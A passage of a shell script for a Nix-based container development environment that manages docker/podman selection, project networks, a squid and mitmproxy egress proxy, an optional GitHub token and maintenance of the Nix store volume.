        opt = { number = true, relativenumber = false, wrap = false, signcolumn = "yes" },
      },
    },
  },
}, {
  install = { colorscheme = { "vscode", "astrodark" } },
  ui = { backdrop = 100 },
  performance = { rtp = { disabled_plugins = { "gzip", "tarPlugin", "tohtml", "zipPlugin" } } },
})

-- Clipboard over SSH via OSC 52. Yanks to "+"/"*" are relayed to the terminal
-- as an OSC 52 escape, so they land on your LOCAL machine's clipboard even when
-- nvim runs headless over ssh. Registered on VeryLazy so it runs AFTER
-- AstroNvim's own (deferred) clipboard setup — otherwise AstroNvim overwrites it.
vim.api.nvim_create_autocmd("User", {
  pattern = "VeryLazy",
  once = true,
  callback = function()
    vim.opt.clipboard = "unnamedplus"
    local ok, osc52 = pcall(require, "vim.ui.clipboard.osc52")
    if ok then
      vim.g.clipboard = {
        name = "OSC 52",
        copy = { ["+"] = osc52.copy("+"), ["*"] = osc52.copy("*") },
        paste = { ["+"] = osc52.paste("+"), ["*"] = osc52.paste("*") },
      }
    end
  end,
})
NIXENV_NVIM

  cat > "$c/home-skel/.ssh/config" <<'NIXENV_SSHCFG'
# Per-project SSH config. Drop private keys in this folder (mode 600).
# Example:
# Host github.com
#   User git
#   AddKeysToAgent yes
#   IdentityFile ~/.ssh/id_ed25519
NIXENV_SSHCFG

  [ -f "$c/home-skel/.ssh/known_hosts" ] || : > "$c/home-skel/.ssh/known_hosts"
  chmod 700 "$c/home-skel/.ssh"
  chmod 600 "$c/home-skel/.ssh/config" "$c/home-skel/.ssh/known_hosts" 2>/dev/null || true
}

have() { command -v "$1" >/dev/null 2>&1; }

# Decide which container engine to use (docker or podman). Order:
#   1. CONTAINER_ENGINE env override
#   2. remembered choice in $ENGINE_FILE
#   3. auto-detect; if BOTH are present, prompt (and remember the answer)
resolve_engine() {
  [ -n "$ENGINE" ] && return 0

  if [ -n "$CONTAINER_ENGINE" ]; then
    have "$CONTAINER_ENGINE" || die "CONTAINER_ENGINE='$CONTAINER_ENGINE' not found on PATH"
    ENGINE="$CONTAINER_ENGINE"; return 0
  fi

  if [ -f "$ENGINE_FILE" ]; then
    local saved; saved="$(cat "$ENGINE_FILE" 2>/dev/null || true)"
    if have "$saved"; then ENGINE="$saved"; return 0; fi
  fi

  local d=0 p=0
  have docker && d=1
  have podman && p=1

  if [ "$d" = 1 ] && [ "$p" = 1 ]; then
    local choice=""
    if [ -t 0 ]; then
      printf 'Both docker and podman are available. Which to use? [docker/podman] (docker): '
      read -r choice || true
    fi
    case "$choice" in
      podman|p)        ENGINE=podman;;
      ""|docker|d)     ENGINE=docker;;
      *) die "invalid choice: $choice";;
    esac
    mkdir -p "$(dirname "$ENGINE_FILE")" && printf '%s\n' "$ENGINE" > "$ENGINE_FILE"
    ok "Using container engine: $ENGINE  (remembered in $ENGINE_FILE — delete it to re-choose)"
  elif [ "$d" = 1 ]; then ENGINE=docker
  elif [ "$p" = 1 ]; then ENGINE=podman
  else return 1
  fi
}

# Qualify image names with docker.io for podman (which doesn't assume a default
# registry for short names); a no-op for docker.
img() {
  [ "$ENGINE" = podman ] || { printf '%s' "$1"; return; }
  case "$1" in
    */*)
      # Has a slash: the first component is a registry only if it looks like a
      # host (contains '.' or ':' or is 'localhost'); otherwise it's a repo path.
      case "${1%%/*}" in
        *.*|*:*|localhost) printf '%s' "$1";;
        *) printf 'docker.io/%s' "$1";;
      esac;;
    *) printf 'docker.io/%s' "$1";;        # no slash → Docker Hub short name
  esac
}

require_engine() {
  resolve_engine || die "neither docker nor podman found on PATH"
  "$ENGINE" info >/dev/null 2>&1 || die "$ENGINE not reachable (is the daemon running?)"
  # Decided ONCE, here in the main shell: engine_userns runs inside $(…), where
  # a cached answer would be lost and every call would re-ask the engine.
  if [ "$ENGINE" = podman ] && [ -z "${ENGINE_ROOTLESS:-}" ]; then
    ENGINE_ROOTLESS="$(podman_rootless_probe)"
  fi
}

# true | false — is this podman rootless? Rootful podman (a system service, or
# the dev environment's sidecar reached with --remote) REJECTS --userns=keep-id:
# "keep-id is only supported in rootless mode". Unknown → assume rootless, the
# common desktop case and the old behaviour.
podman_rootless_probe() {
  local r; r="$("$ENGINE" info --format '{{.Host.Security.Rootless}}' 2>/dev/null || true)"
  case "$r" in false) printf false;; *) printf true;; esac
}

# Rootless podman remaps uids; --userns=keep-id makes the container see your real
# host uid (so bind-mounted files stay writable). No-op for docker and for
# rootful podman, where the uid is already the real one.
engine_userns() {
  [ "$ENGINE" = podman ] || return 0
  local rootless="${ENGINE_ROOTLESS:-}"
  [ -n "$rootless" ] || rootless="$(podman_rootless_probe)"
  [ "$rootless" = true ] && printf '%s' "--userns=keep-id"
  return 0
}

# Ensure the shared user network exists. Project containers and the proxy join it
# so the proxy can reach each project by its container name (nixenv-<project>).
# User-defined networks give container-name DNS on both docker and modern podman
# (netavark). Idempotent.
ensure_proxy_net() {
  "$ENGINE" network inspect "$PROXY_NET" >/dev/null 2>&1 || \
    "$ENGINE" network create "$PROXY_NET" >/dev/null 2>&1 || \
    warn "could not create network '$PROXY_NET' (proxy routing may not work)"
}

# The egress container's own network: its route out. Only it and the Caddy
# proxy join it — the link ingress capture runs over — and no project does, so
# nothing else can reach squid or mitmproxy through it.
ensure_egress_net() {
  "$ENGINE" network inspect "$EGRESS_NET" >/dev/null 2>&1 || \
    "$ENGINE" network create "$EGRESS_NET" >/dev/null 2>&1 || \
    warn "could not create network '$EGRESS_NET' (egress will not work)"
}

# Join the egress container to every restricted project's internal net: the
# project reaches squid there — its ONLY way out.
egress_connect_nets() {
  local rp
  for rp in $EGRESS_PROJECTS; do
    "$ENGINE" network connect "$(internal_net "$rp")" "$EGRESS_NAME" >/dev/null 2>&1 || true
  done
  for rp in ${EGRESS_DEPLOYS:-}; do
    "$ENGINE" network connect "$(deploy_net "$rp")" "$EGRESS_NAME" >/dev/null 2>&1 || true
  done
}

# Restart mitmproxy in place (egress.sh's loop starts it again, re-reading
# capture.conf). Also drops the UI's in-memory flows; the files stay.
capture_restart() {
  "$ENGINE" exec "$EGRESS_NAME" sh -c \
    'p="$(cat /data/run/mitm.pid 2>/dev/null)"; [ -z "$p" ] || kill "$p"' >/dev/null 2>&1 || true
}

# Apply regenerated configs to the RUNNING egress container: squid reloads its
# ACLs (no restart, so open tunnels survive) and mitmproxy restarts only if its
# listeners changed. Run write_egress_configs first.
egress_reload() {
  "$ENGINE" exec "$EGRESS_NAME" "$PROFILE/bin/squid" -f /etc/egress/squid.conf -k reconfigure >/dev/null 2>&1 \
    || { warn "squid did not reload in '$EGRESS_NAME'"; return 1; }
  [ "${CAPTURE_CHANGED:-0}" = 1 ] && capture_restart
  return 0
}

# Before the helpers moved to '<prefix>__…', they were '<prefix>-proxy' and
# '<prefix>-egress' — in the projects' namespace. Remove those leftovers: the
# old proxy still holds the published ports, so the new one couldn't start.
# Identified by their command (/etc/egress/…), never by name alone, so a
# project container (it runs the entrypoint) is never mistaken for one.
# usage: remove_legacy_helper proxy|egress
remove_legacy_helper() {
  local c="${CONTAINER_PREFIX}-$1" cmd
  container_exists "$c" || return 0
  cmd="$("$ENGINE" inspect -f '{{json .Config.Cmd}}' "$c" 2>/dev/null || true)"
  case "$cmd" in
    *"/etc/egress/"*)
      "$ENGINE" rm -f "$c" >/dev/null 2>&1 || true
      log "removed the old '$c' (renamed '${CONTAINER_PREFIX}__$1')";;
  esac
  return 0
}

# Start or refresh the egress container (squid, + mitmproxy while a project is
# captured), separate from the Caddy proxy so recreating Caddy — every restricted
# 'run' does, for its relays — no longer cuts every project off the network.
# Run write_egress_configs first. A running container is only reloaded; it is
# recreated only when missing, or when it still publishes a port (the mitmweb UI
# used to be on 127.0.0.1:8081; Caddy now serves it as <project>-mitm.<domain>).
egress_up() {
  remove_legacy_helper egress
  if [ -z "${EGRESS_PROJECTS:-}${EGRESS_DEPLOYS:-}" ]; then
    if container_exists "$EGRESS_NAME"; then
      "$ENGINE" rm -f "$EGRESS_NAME" >/dev/null 2>&1 || true
      log "no restricted project or deploy allowlist — removed the egress proxy '$EGRESS_NAME'"
    fi
    return 0
  fi
  ensure_egress_net
  if container_running "$EGRESS_NAME" \
     && ! "$ENGINE" port "$EGRESS_NAME" 2>/dev/null | grep -q .; then
    if [ "$(egress_script_sum)" != "$("$ENGINE" inspect -f "{{index .Config.Labels \"$EGRESS_SUM_LABEL\"}}" "$EGRESS_NAME" 2>/dev/null)" ]; then
      # egress.sh is read ONCE, at container start (capture_loop lives in that
      # shell's memory), so a rewritten script never reaches a running
      # container: one predating the link-subnet fix kept binding mitmweb and
      # the ingress listeners to 127.0.0.1 — 502 on <p>-<port> and <p>-mitm.
      log "egress startup script changed — recreating '$EGRESS_NAME'"
    else
      egress_connect_nets
      egress_reload && return 0
      warn "recreating '$EGRESS_NAME'"
    fi
  fi
  "$ENGINE" rm -f "$EGRESS_NAME" >/dev/null 2>&1 || true
  mkdir -p "$EGRESS_DATA_DIR"
  log "Starting egress proxy '$EGRESS_NAME' (squid${CAPTURE_PROJECTS:+ + mitmproxy capturing:$CAPTURE_PROJECTS})"
  egress_run || die "failed to start the egress proxy '$EGRESS_NAME'"
  egress_connect_nets
}
# Checksum of the egress.sh a container runs, stored as a label at creation
# so egress_up can tell when the running one is stale. cksum: POSIX, on macOS too.
EGRESS_SUM_LABEL="nixenv.egress-sh"
egress_script_sum() {
  cksum < "$PROXY_DIR/egress/egress.sh" 2>/dev/null | awk '{print $1 "-" $2}'
}
egress_run() {
  "$ENGINE" rm -f "$EGRESS_NAME" >/dev/null 2>&1 || true
  "$ENGINE" run -d \
    --name "$EGRESS_NAME" \
    --label "$EGRESS_SUM_LABEL=$(egress_script_sum)" \
    --network "$EGRESS_NET" \
    --network-alias "$EGRESS_LINK" \
    --user "$(id -u):$(id -g)" \
    $(engine_userns) \
    $(container_hardening_args) \
    -v "$NIX_VOLUME":/nix:ro \
    -v "$PROXY_DIR/egress":/etc/egress:ro \
    -v "$EGRESS_DATA_DIR":/data \
    -e HOME=/data -e PYTHONUNBUFFERED=1 \
    -w /data \
    "$(img "$RUNTIME_IMAGE")" \
    sh /etc/egress/egress.sh >/dev/null
}

# mitmproxy writes its CA on first start. Wait for it (≤20s) so a container
# created right after 'capture on' can mount it. Returns 1 if it never appears.
capture_wait_ca() {
  local f="$EGRESS_DATA_DIR/mitmproxy/mitmproxy-ca-cert.pem" i=0
  while [ ! -s "$f" ]; do
    i=$((i + 1)); [ "$i" -gt 20 ] && return 1
    sleep 1
  done
}

# Settings fixed when a project container is CREATED, which a running one may
# predate. Warns (returns 1) when '<project>' needs 'stop && run'; $2=1 for a
# restricted project.
container_needs_recreate() {
  local name="$1" restricted="$2" cname env mounts stale=""
  cname="$(container_name "$name")"
  env="$("$ENGINE" inspect -f '{{range .Config.Env}}{{println .}}{{end}}' "$cname" 2>/dev/null || true)"
  mounts="$("$ENGINE" inspect -f '{{range .Mounts}}{{.Destination}} {{end}}' "$cname" 2>/dev/null || true)"
  if [ "$restricted" = 1 ] && ! printf '%s\n' "$env" | grep -qx "NIXENV_EGRESS_PROXY=http://$EGRESS_NAME:$EGRESS_PORT"; then
    warn "'$name' still points at the OLD egress proxy (squid now runs in '$EGRESS_NAME') — it has no network"
    stale=1
  fi
  # The loopback relays (public URLs from inside) target the proxy by name.
  if printf '%s\n' "$env" | grep -q '^NIXENV_PROXY_NAME=' \
     && ! printf '%s\n' "$env" | grep -qx "NIXENV_PROXY_NAME=$PROXY_NAME"; then
    warn "'$name' still points at the OLD proxy name (now '$PROXY_NAME') — its public URLs fail from inside"
    stale=1
  fi
  if [ "$restricted" = 1 ] && capture_ca_trusted "$name" && [ -s "$EGRESS_DATA_DIR/mitmproxy/mitmproxy-ca-cert.pem" ] \
     && ! printf '%s' "$mounts" | grep -q '/etc/nixenv-capture-ca.crt'; then
    warn "'$name' does not trust the capture CA yet — its HTTPS requests fail while capture is on"
    stale=1
  fi
  # Memory/CPU limits ('limits'): the label records what the container was
  # created with; no label = created before limits existed = none.
  local want have
  want="$(project_limits_summary "$name" 2>/dev/null)"
  have="$("$ENGINE" inspect -f "{{index .Config.Labels \"$LIMITS_LABEL\"}}" "$cname" 2>/dev/null || true)"
  case "$have" in '<no value>') have="";; esac
  if [ "$want" != "$have" ]; then
    warn "'$name' runs with limits '${have:-none}', but $(project_dir "$name")/limits says '${want:-none}'"
    stale=1
  fi
  # <project>/env: a container created before it has no /etc/nixenv/env.sh.
  if [ "$(project_env_count "$name")" != 0 ] && ! printf '%s' "$mounts" | grep -q '/etc/nixenv/env.sh'; then
    warn "'$name' was started before <project>/env existed — its variables are not set there"
    stale=1
  fi
  [ -n "$stale" ] || return 0
  echo "    apply it with: $0 stop $name && $0 start $name"
  return 1
}

# Start the shared proxy the first time a project runs (unless PROXY_AUTOSTART=0).
# No-op when it's already running; non-fatal so a proxy failure never breaks 'run'
# (the subshell contains any die from cmd_proxy).
ensure_proxy_running() {
  [ "$PROXY_AUTOSTART" = 1 ] || return 0
  container_running "$PROXY_NAME" && return 0
  log "Auto-starting shared proxy (PROXY_AUTOSTART=0 to disable)"
  # Auto-start must never block on a password prompt: default to NOT running
  # 'mkcert -install' here (explicit '$0 proxy up' installs it, with an
  # explanation). A user who exported PROXY_MKCERT_INSTALL keeps their choice.
  (
    PROXY_MKCERT_INSTALL="${PROXY_MKCERT_INSTALL:-0}"
    cmd_proxy up
  ) || warn "proxy auto-start failed — start it with '$0 proxy up' (needs caddy: '$0 build')"
}

# Host addresses the proxy's 80/443 are published on, one per line: 127.0.0.1
# plus the IPv4 literals in PROXY_BIND (e.g. a Tailscale 100.x address, to
# reach the projects from your other devices). Anything else is skipped with a
# warning: it becomes a -p argument. 0.0.0.0 (every interface) replaces the
# rest — the engine can't also bind 127.0.0.1 on the same port.
proxy_bind_addrs() {
  local a out="127.0.0.1" o1 o2 o3 o4 rest
  for a in $(printf '%s' "$PROXY_BIND" | tr ',' ' '); do
    IFS=. read -r o1 o2 o3 o4 rest <<EOF
$a
EOF
    case "$a" in *[!0-9.]*|.*|*.|*..*) o4="";; esac
    if [ -z "$o4" ] || [ -n "$rest" ] || [ "$o1" -gt 255 ] || [ "$o2" -gt 255 ] \
       || [ "$o3" -gt 255 ] || [ "$o4" -gt 255 ]; then
      warn "PROXY_BIND: '$a' is not an IPv4 address — ignored" >&2
      continue
    fi
    if [ "$a" = 0.0.0.0 ]; then out="0.0.0.0"; break; fi
    case "
$out
" in *"
$a
"*) ;; *) out="$out
$a" ;; esac
  done
  printf '%s\n' "$out"
}

# Checksum of what the proxy container fixes at CREATION — start.sh (relays),
# its published ports and the cert mount — stored as a label so a restricted
# 'run' can hot-reload a proxy that already has them instead of recreating it
# (a recreate cuts every relayed ssh/zmx session). Run write_egress_configs first.
PROXY_SUM_LABEL="nixenv.proxy-start"
proxy_start_sum() {
  { cat "$PROXY_DIR/egress/start.sh" 2>/dev/null
    printf '%s\n' "cert=$1" "http=$PROXY_HTTP_PORT https=$PROXY_HTTPS_PORT" ${EGRESS_PUB[@]+"${EGRESS_PUB[@]}"}
    proxy_bind_addrs 2>/dev/null
  } | cksum | awk '{print $1 "-" $2}'
}

# After a restricted project starts: make the proxy carry its ACL and relays.
# Hot reload when the running proxy was created with the same relays/ports/cert
# (the usual restart of a known project); 'proxy up' (recreate) otherwise.
proxy_refresh_for_run() {
  if container_running "$PROXY_NAME" && proxy_serves_dashboard; then
    local cert=0
    [ -f "$PROXY_DIR/certs/wildcard.pem" ] && cert=1
    write_egress_configs
    local CAPTURE_PENDING="$CAPTURE_CHANGED"   # the pass below must still restart mitmproxy
    if [ "$(proxy_start_sum "$cert")" = \
         "$("$ENGINE" inspect -f "{{index .Config.Labels \"$PROXY_SUM_LABEL\"}}" "$PROXY_NAME" 2>/dev/null)" ]; then
      ( cmd_proxy reload ) && return 0
      warn "hot reload failed — recreating the proxy"
    fi
  fi
  ( PROXY_MKCERT_INSTALL="${PROXY_MKCERT_INSTALL:-0}"; cmd_proxy up )
}

# --privileged for the nix builder so source builds using bwrap/user namespaces
# (e.g. zmx) work inside the builder container. No-op when disabled.
builder_priv() {
  [ "$BUILDER_PRIVILEGED" = 1 ] && printf '%s' "--privileged"
}

# ── GitHub token (optional) ──────────────────────────────────────────────────
# Resolving `github:` flake inputs (nixpkgs) goes through api.github.com, which
# allows 60 anonymous requests per hour PER IP ADDRESS. Behind a shared IP — an
# office network, a VPN, CI — everyone shares those 60, and `build`/`update`
# fail with "API rate limit exceeded". A token lifts it to 5,000/hour.
# Source order: $GITHUB_TOKEN, then $GITHUB_TOKEN_FILE. It is given ONLY to
# builds of nixenv's own flake, never to a project's (untrusted) flake.
GITHUB_TOKEN_URL="https://github.com/settings/personal-access-tokens/new?name=nixenv&description=Read-only%20access%20to%20public%20repositories%2C%20so%20Nix%20can%20resolve%20nixpkgs%20without%20hitting%20GitHub%27s%20anonymous%20API%20rate%20limit.&expires_in=366"

github_token() {
  if [ -n "${GITHUB_TOKEN:-}" ]; then printf '%s' "$GITHUB_TOKEN"; return 0; fi
  [ -f "$GITHUB_TOKEN_FILE" ] && tr -d '[:space:]' < "$GITHUB_TOKEN_FILE"
  return 0
}

# A token goes into NIX_CONFIG, so only accept the characters GitHub uses —
# anything else (a stray newline, a pasted command) could inject nix settings.
valid_github_token() {
  case "$1" in
    ""|*[!A-Za-z0-9_]*) return 1;;
    ghp_*|github_pat_*|gho_*|ghu_*|ghs_*) return 0;;
  esac
  return 1
}

save_github_token() {
  mkdir -p "$(dirname "$GITHUB_TOKEN_FILE")"
  ( umask 077; printf '%s\n' "$1" > "$GITHUB_TOKEN_FILE" )
  chmod 600 "$GITHUB_TOKEN_FILE" 2>/dev/null || true
  rm -f "$GITHUB_TOKEN_SKIP"
  ok "GitHub token saved to $GITHUB_TOKEN_FILE (mode 600)"
}

github_rate_limit_note() {
  warn "Nix looks up nixpkgs through GitHub's API, which allows only 60 anonymous"
  warn "requests per hour per IP address. On a shared IP (office network, VPN, CI)"
  warn "everyone shares those 60, so 'build' and 'update' can fail with"
  warn "\"API rate limit exceeded\". A GitHub token raises the limit to 5,000/hour."
  echo "    Optional — create one (public repositories, read-only, nothing else):"
  echo "      $GITHUB_TOKEN_URL"
  echo "    It is stored in $GITHUB_TOKEN_FILE and only used for nixenv's own"
  echo "    toolchain, never for a project's flake."
}

# Ask ONCE, on the first build/update without a token. Enter skips and is
# remembered; `github-token` sets or changes it later. Never prompts without a TTY.
ensure_github_token() {
  [ -n "$(github_token)" ] && return 0
  [ -f "$GITHUB_TOKEN_SKIP" ] && return 0
  echo
  github_rate_limit_note
  if [ ! -t 0 ]; then
    echo "    (no terminal — continuing without a token; set GITHUB_TOKEN or run '$0 github-token')"
    echo
    return 0
  fi
  local tok=""
  printf '    Paste a token, or press Enter to continue without one: '
  read -rs tok || true
  echo
  tok="$(printf '%s' "$tok" | tr -d '[:space:]')"
  if [ -z "$tok" ]; then
    mkdir -p "$(dirname "$GITHUB_TOKEN_SKIP")"; : > "$GITHUB_TOKEN_SKIP"
    log "continuing without a token (won't ask again — add one any time: $0 github-token)"
  elif valid_github_token "$tok"; then
    save_github_token "$tok"
  else
    warn "that doesn't look like a GitHub token (expected ghp_… or github_pat_…) — not saved"
  fi
  echo
}

# github-token [--clear|--status] — set, replace, remove or inspect the token.
cmd_github_token() {
  case "${1:-}" in
    --clear|clear)
      rm -f "$GITHUB_TOKEN_FILE"; ok "removed $GITHUB_TOKEN_FILE" ;;
    --status|status)
      if [ -n "${GITHUB_TOKEN:-}" ]; then ok "using \$GITHUB_TOKEN from the environment"
      elif [ -s "$GITHUB_TOKEN_FILE" ]; then ok "token stored in $GITHUB_TOKEN_FILE"
      else warn "no GitHub token — builds use GitHub's anonymous limit (60 requests/hour per IP)"; fi ;;
    "")
      rm -f "$GITHUB_TOKEN_SKIP"
      github_rate_limit_note
      [ -t 0 ] || die "needs a terminal — or put the token in $GITHUB_TOKEN_FILE yourself"
      local tok=""
      printf '    Paste the token: '
      read -rs tok || true; echo
      tok="$(printf '%s' "$tok" | tr -d '[:space:]')"
      valid_github_token "$tok" || die "that doesn't look like a GitHub token (expected ghp_… or github_pat_…)"
      save_github_token "$tok" ;;
    *) die "usage: $0 github-token [--clear|--status]" ;;
  esac
}

# The builder script for `build`: BUILD the flake first, then point the profile
# at the result in one step (a new generation). The old profile stays live the
# whole time, so a running container keeps its tools during a long build and
# keeps them when the build fails (rate limit, 401, hash mismatch); before,
# the profile was deleted up front. --set REPLACES the contents, so a package
# removed from the flake disappears (why the profile used to be reset). Old
# generations remain as a rollback until `gc`. Run as
#   sh -euc "$(profile_switch_script)" sh <flake ref> <profile>
# so the values are positional args, never spliced into the code.
profile_switch_script() {
  # shellcheck disable=SC2016
  printf '%s\n' 'ref="$1"; prof="$2"' \
    'mkdir -p "$(dirname "$prof")"' \
    'echo "--- building $ref (the current profile stays in place until this succeeds) ---"' \
    'nix build "$ref" --no-link --print-out-paths --print-build-logs > /tmp/nixenv-out' \
    'out="$(tail -n 1 /tmp/nixenv-out)"' \
    '[ -n "$out" ] && [ -d "$out" ] || { echo "nix build printed no output path" >&2; exit 1; }' \
    'echo "--- switching $prof → $out ---"' \
    'nix-env --profile "$prof" --set "$out"' \
    'echo "--- on PATH ---"' \
    'ls -1 "$prof/bin" 2>/dev/null | head -n 40 || true'
  printf 'exit 0\n'
}

# Run a builder command, echoing its output, and explain a GitHub rate limit or
# a rejected token if that's what made it fail. $1 = base|project.
run_builder() {
  local kind="$1" log rc=0; shift
  log="$(mktemp)"
  if "$@" 2>&1 | tee "$log"; then rc=0; else rc=$?; fi
  if [ "$rc" != 0 ]; then
    if grep -q 'rate limit exceeded' "$log" 2>/dev/null; then
      echo
      if [ "$kind" = project ]; then
        warn "GitHub's API rate limit was hit while resolving this PROJECT's flake inputs."
        warn "Project builds never get your token (a project's flake is untrusted), so:"
        echo "    wait for the limit to reset (up to an hour), or lock the inputs once in"
        echo "    the repo ('nix flake lock') so a build doesn't need to look them up."
      elif [ -n "$(github_token)" ]; then
        warn "GitHub's API rate limit was hit even with a token — wait a little and retry."
      else
        github_rate_limit_note
        echo "    Then:  $0 github-token   (or: GITHUB_TOKEN=\$(gh auth token) $0 …)"
      fi
    elif grep -qE 'Bad credentials|HTTP error 401' "$log" 2>/dev/null && [ -n "$(github_token)" ]; then
      echo
      warn "GitHub rejected the stored token — it has probably expired or been revoked."
      echo "    Replace it:  $0 github-token      Remove it:  $0 github-token --clear"
    fi
  fi
  rm -f "$log"
  return "$rc"
}

# Without the GitHub token: for builder runs that fetch nothing (gc, roots).
# auto-optimise-store hardlinks each new path as it is added, instead of a full
# `nix store optimise` pass over the whole store after every build.
nix_config_local() {
  printf 'experimental-features = nix-command flakes\nmax-jobs = auto\nauto-optimise-store = true'
}
# NIX_CONFIG for builder containers. Carries the optional GitHub token (see
# github_token) so `github:` inputs don't hit the anonymous API limit.
nix_config() {
  nix_config_local
  local tok; tok="$(github_token)"
  if [ -n "$tok" ] && valid_github_token "$tok"; then
    printf '\naccess-tokens = github.com=%s' "$tok"
  fi
}

# NIX_CONFIG for building a PROJECT's flake — untrusted input:
#   * no access token: a build script could read it from the environment;
#   * accept-flake-config = false: a flake's nixConfig could otherwise add its
#     own substituter AND trusted key, and have attacker-signed binaries land in
#     the SHARED store that every project uses;
#   * sandbox = true with fallback: builds are sandboxed wherever the builder can
#     create namespaces (e.g. BUILDER_PRIVILEGED=1); an unprivileged builder
#     container usually can't, and Nix then falls back to building unsandboxed.
#     The trust boundary is documented rather than assumed.
nix_config_project() {
  nix_config_local; printf '\n'
  printf 'accept-flake-config = false\nsandbox = true\nsandbox-fallback = true'
}

# ── Volume helpers ───────────────────────────────────────────────────────────
volume_exists()  { "$ENGINE" volume inspect "$NIX_VOLUME" >/dev/null 2>&1; }
ensure_volume()  {
  if volume_exists; then
    ok "Volume '$NIX_VOLUME' already exists"
  else
    log "Creating standalone volume '$NIX_VOLUME'"
    "$ENGINE" volume create "$NIX_VOLUME" >/dev/null
    ok "Volume created"
  fi
}

# The store volume IS the builder image's /nix (Docker seeds an empty volume
# from the image). A garbage collect can therefore delete the builder's OWN
# toolchain — sh, coreutils, even nix — leaving a volume nothing can build in
# ("exec: sh: executable file not found"). Restore it by mounting the volume
# somewhere OTHER than /nix, so the image's intact store is visible to copy from.
# Existing files are never clobbered (-n), so our packages and DB survive.
ensure_builder_usable() {
  volume_exists || return 0
  if "$ENGINE" run --rm -v "$NIX_VOLUME":/nix "$(img "$BUILDER_IMAGE")" \
       nix --version >/dev/null 2>&1; then
    ensure_builder_current
    return 0
  fi

  warn "the store volume has no working nix (a previous 'gc' collected the builder's tools)"
  log "restoring the builder toolchain from $BUILDER_IMAGE — no downloads"
  "$ENGINE" run --rm -v "$NIX_VOLUME":/mnt "$(img "$BUILDER_IMAGE")" \
    sh -c 'cp -an /nix/store/. /mnt/store/ 2>/dev/null; cp -an /nix/var/. /mnt/var/ 2>/dev/null; true' \
    >/dev/null 2>&1 || true

  if "$ENGINE" run --rm -v "$NIX_VOLUME":/nix "$(img "$BUILDER_IMAGE")" \
       nix --version >/dev/null 2>&1; then
    ok "builder toolchain restored"
  else
    die "could not repair the store volume — run '$0 clean' then '$0 build' (re-downloads everything)"
  fi
}

# The volume is mounted over the image's /nix, and an engine seeds a volume
# from the image only while it is EMPTY. So the nix that runs (the image's PATH
# goes through /nix/var/nix/profiles/default) is the one the FIRST builder
# image put there: bumping BUILDER_IMAGE changed nothing on existing machines,
# only on fresh ones. When the versions differ, copy the image's store in,
# register it in the volume's database, and point the default profile at the
# image's. Best effort: on failure the old nix keeps working.
ensure_builder_current() {
  local want have
  want="$("$ENGINE" run --rm "$(img "$BUILDER_IMAGE")" nix --version 2>/dev/null)" || return 0
  have="$("$ENGINE" run --rm -v "$NIX_VOLUME":/nix "$(img "$BUILDER_IMAGE")" nix --version 2>/dev/null)" || return 0
  [ -n "$want" ] && [ "$want" != "$have" ] || return 0
  log "the store volume runs '$have' but $BUILDER_IMAGE ships '$want' — upgrading the volume's nix"
  # 1. The image's own /nix: copy its store into the volume (at /mnt), record
  #    the registrations and the profile the image's PATH points at.
  "$ENGINE" run --rm -v "$NIX_VOLUME":/mnt "$(img "$BUILDER_IMAGE")" sh -euc '
    cp -an /nix/store/. /mnt/store/
    nix-store --dump-db > /mnt/var/nix/.nixenv-image-db
    readlink -f /nix/var/nix/profiles/default > /mnt/var/nix/.nixenv-image-profile
  ' >/dev/null 2>&1 || { warn "could not copy $BUILDER_IMAGE's nix into the store volume"; return 0; }
  # 2. The volume as /nix: register those paths, then switch the profile.
  "$ENGINE" run --rm -v "$NIX_VOLUME":/nix -e NIX_CONFIG="$(nix_config_local)" \
    "$(img "$BUILDER_IMAGE")" sh -euc '
    nix-store --load-db < /nix/var/nix/.nixenv-image-db
    nix-env --profile /nix/var/nix/profiles/default --set "$(cat /nix/var/nix/.nixenv-image-profile)"
    rm -f /nix/var/nix/.nixenv-image-db /nix/var/nix/.nixenv-image-profile
  ' >/dev/null 2>&1 || { warn "could not switch the store volume to $BUILDER_IMAGE's nix"; return 0; }
  have="$("$ENGINE" run --rm -v "$NIX_VOLUME":/nix "$(img "$BUILDER_IMAGE")" nix --version 2>/dev/null || true)"
  if [ "$have" = "$want" ]; then ok "builder nix upgraded: $want"
  else warn "the store volume still runs '$have' (wanted '$want')"; fi
}

# Register the builder's own toolchain as GC roots so a collect can never
# remove the tools the next build needs. Idempotent; safe to call before any gc.
protect_builder_toolchain() {
  "$ENGINE" run --rm -v "$NIX_VOLUME":/nix \
    -e NIX_CONFIG="$(nix_config_local)" "$(img "$BUILDER_IMAGE")" \
    sh -euc '
      mkdir -p /nix/var/nix/gcroots
      for b in nix sh bash cp du tail env; do
        p="$(command -v "$b" 2>/dev/null)" || continue
        [ -n "$p" ] || continue
        nix-store --add-root "/nix/var/nix/gcroots/nixenv-builder-$b" \
          --indirect -r "$(readlink -f "$p")" >/dev/null 2>&1 || true
      done
    ' >/dev/null 2>&1 || warn "could not pin the builder toolchain as a GC root"
}

# Human-readable size of the store volume. Uses the RUNTIME image on purpose:
# the builder's coreutils live inside the store itself, so after a GC its `du`
# may be gone. debian:stable-slim ships its own /bin.
store_size() {
  "$ENGINE" run --rm -v "$NIX_VOLUME":/nix "$(img "$RUNTIME_IMAGE")" \
    du -sh /nix 2>/dev/null | cut -f1 || echo '?'
}

# True once the shared profile has been populated inside the volume.
store_is_populated() {
  "$ENGINE" run --rm -v "$NIX_VOLUME":/nix "$(img "$BUILDER_IMAGE")" \
    sh -c "[ -e '$PROFILE/bin' ]" >/dev/null 2>&1
}

# ── Project helpers ──────────────────────────────────────────────────────────
# Validate a project name once, at creation: it becomes a container name, volume
# names, a hostname, and a proxy subdomain, so keep it to a safe charset. Also
# reserve 'proxy' and 'egress' (their container names are the shared ones).
valid_project_name() {
  case "$1" in
    proxy) warn "'proxy' is reserved (container name '$PROXY_NAME' is the shared proxy)"; return 1;;
    egress) warn "'egress' is reserved (container name '$EGRESS_NAME' is the shared egress proxy)"; return 1;;
    ""|*[!a-zA-Z0-9_-]*) warn "project names may only contain letters, digits, '-' and '_'"; return 1;;
    -*) warn "project names may not start with '-'"; return 1;;
  esac
  return 0
}
project_dir()     { printf '%s/%s' "$PROJECTS_DIR" "$1"; }
app_volume()      { printf '%s_%s_app'  "$CONTAINER_PREFIX" "$1"; }   # e.g. nixenv_myapp_app       → /app
home_volume()     { printf '%s_%s_home' "$CONTAINER_PREFIX" "$1"; }   # e.g. nixenv_myapp_home      → /home/app
db_volume()       { printf '%s_%s_databases' "$CONTAINER_PREFIX" "$1"; } # e.g. nixenv_myapp_databases → /databases
